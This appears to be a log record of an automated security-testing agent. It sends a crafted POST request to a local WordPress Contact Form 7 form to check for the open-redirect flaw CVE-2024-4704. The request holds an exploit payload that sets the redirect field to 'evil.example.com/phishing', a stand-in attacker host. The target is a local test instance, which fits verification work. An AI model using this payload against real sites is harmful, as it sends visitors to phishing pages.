# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造Open Redirect payload验证CVE-2024-4704

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否包含302跳转或Location头指向外部域名","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"evil.example.com","method":"POST","post-params":"_wpcf7=680\u0026_wpcf7_version=5.9.5\u0026_wpcf7_locale=en_US\u0026_wpcf7_unit_tag=wpcf7-f680-p95-o1\u0026_wpcf7_container_post=95\u0026_wpcf7_posted_data_hash=\u0026your-name=test\u0026your-email=test@test.com\u0026your-subject=test\u0026your-message=test\u0026_wpcf7_redirect=http://evil.example.com/phishing","redirect-times":0,"regexp-match":"Location:|302|evil\\.example\\.com","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32799/index.php/contact/"},"human_readable_thought":"构造Open Redirect payload验证CVE-2024-4704","identifier":"verify_cve_2024_4704_redirect","next_movements":[{"id":"verify_cve_2024_4704_open_redirect","op":"doing"}]}
```

